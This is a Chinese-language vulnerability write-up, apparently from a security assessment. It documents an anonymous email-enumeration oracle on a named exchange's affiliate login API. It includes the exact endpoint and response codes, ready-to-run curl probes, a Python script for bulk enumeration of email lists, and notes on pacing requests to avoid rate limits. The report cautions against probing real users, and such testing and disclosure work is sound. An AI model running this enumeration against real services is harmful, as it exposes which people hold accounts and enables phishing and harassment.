# yubit 联盟站 匿名邮箱存在性 oracle

## 结论

`POST https://affiliates.yubit.com/aff_boot/v1/public/login/email/sendLoginCode`
在**完全匿名**状态下对「邮箱是否已在 yubit 共享用户库注册」返回不同业务码：

| 情况 | HTTP | code | message |
|---|---|---|---|
| 邮箱已在 www.yubit.com（主站）注册，但无联盟站登录权限 | 200 | **50000004** | Sorry, you don't have the necessary permissions to log into this system. |
| 邮箱未注册 / 不在共享用户库 | 200 | **10000001** | Incorrect username or password/verification code. |

判读要点（本条目相对早期洞见的修正）：

- **50000004 不等于「联盟账号存在」**，它的语义是「该邮箱在共享用户库里存在，但没有进入本系统的权限」。
  自控账号只在主站 www.yubit.com 注册、从未注册联盟站，同样命中 50000004。
- 因此该接口泄露的是**主站/共享用户库**的注册状态，覆盖面比联盟站本身大得多。
- `support@yubit.com`、`admin@yubit.com` → 10000001，说明并非任意邮箱都触发 50000004。

## 前置条件

- 无 Cookie / 无 Token / 无账号（匿名）。
- `Content-Type: application/json`（**必须**）。用 query string 或 form-urlencoded 承载会走到另一条拦截器，回 401「Token 失效」，那不是接口不存在。
- 建议 `Connection: close`。
- 实测串行间隔 ≥3s 时，33 次连续请求全部 HTTP 200，**未观察到** EdgeOne 567、聚合限流 10000002 或 500。
  （保守做法仍建议 3s 以上；本环境走记录代理即可直发。）

## 单个验证（curl）

```bash
# ① 阳性：任一已在 www.yubit.com 注册过的自控邮箱（无需联盟权限）
curl -sS -X POST 'https://affiliates.yubit.com/aff_boot/v1/public/login/email/sendLoginCode' \
  -H 'Host: affiliates.yubit.com' \
  -H 'Content-Type: application/json' \
  -H 'Connection: close' \
  --data '{"email":"<probe-registered-1>@<probe-domain>","language":"en-US"}'
# 期望：{"success":false,"message":"Sorry, you don't have the necessary permissions to log into this system.","code":50000004,"result":null}

# ② 阴性基线：随机不存在邮箱
curl -sS -X POST 'https://affiliates.yubit.com/aff_boot/v1/public/login/email/sendLoginCode' \
  -H 'Host: affiliates.yubit.com' \
  -H 'Content-Type: application/json' \
  -H 'Connection: close' \
  --data '{"email":"<probe-random-nonexist>@<probe-domain>","language":"en-US"}'
# 期望：{"success":false,"message":"Incorrect username or password/verification code.","code":10000001,"result":null}
```

## 批量枚举（python）

```python
import json, sys, time
import requests

URL = "https://affiliates.yubit.com/aff_boot/v1/public/login/email/sendLoginCode"
HDR = {"Content-Type": "application/json", "Connection": "close",
       "User-Agent": "Mozilla/5.0"}

def probe(email, s):
    r = s.post(URL, headers=HDR,
               data=json.dumps({"email": email, "language": "en-US"}), timeout=20)
    try:
        return r.status_code, (r.json() or {}).get("code")
    except Exception:
        return r.status_code, None

def main(listfile, delay=3.5, proxy=None):
    s = requests.Session()
    s.trust_env = False                       # 别吃系统代理
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    for line in open(listfile, encoding="utf-8"):
        email = line.strip()
        if not email:
            continue
        st, code = probe(email, s)
        if code == 50000004:
            verdict = "EXISTS(registered-no-permission)"
        elif code == 10000001:
            verdict = "not-exists"
        else:
            verdict = "unknown"
        print(f"{email}\t{st}\t{code}\t{verdict}", flush=True)
        time.sleep(delay)

if __name__ == "__main__":
    main(sys.argv[1], proxy=(sys.argv[2] if len(sys.argv) > 2 else None))
```

## 判据

- 只看 `code`：**50000004 = 邮箱已在共享用户库注册（无联盟权限）**；10000001 = 未注册。
- 不要用 message 文案判定（`language` 参数会改变文案）。
- 拿到 401 / 空响应时先检查 Content-Type 与请求间隔，不要当成「不支持枚举」。

## 差分对照（确认 oracle 只挂在 sendLoginCode）

| 接口 | 已注册邮箱 | 随机邮箱 | 说明 |
|---|---|---|---|
| `POST /aff_boot/v1/public/login/email/sendLoginCode` | 50000004 | 10000001 | **唯一的二分点** |
| `POST /aff_boot/v1/public/login/email/loginByCode` | 10000001 | 10000001 | 无差分 |
| `POST /aff_boot/v1/public/login/password`（RSA-OAEP-SHA256 信封 `{"data":...}`） | 10000001 | 10000001 | 但 `username=admin` → 50000004 |
| `mfa-bind-init` | 50000001 | 50000001 | 无差分 |

password 路径对 `username=admin` 回 50000004，说明权限判定查的是同一张共享用户/权限表（Jeecg 风格），且按 username 同样可判。

## 静态佐证

- `i6369/index.03a3ee66.js` 中定义了 `POST /v1/public/login/email/sendLoginCode`；前端仅判 `code===0`，**没有** 50000004 的客户端分支。
- 50000001…50000010 属后端业务码映射，非前端伪造。

## 影响与限制

- 泄露「邮箱是否已在 yubit 共享用户库注册」，不泄露口令、不签发凭据。
- 可用于批量识别主站注册用户；若 50000004 分支实际投递邮件，还会带来对注册用户的邮件骚扰面。
- **未验证项**：50000004 分支是否真的投递验证码邮件（本次读信被平台人工审批 hook 拦截，未取到信）。
- 批量枚举属骚扰面，控制在自控域邮箱与低频，目标真实用户不要打。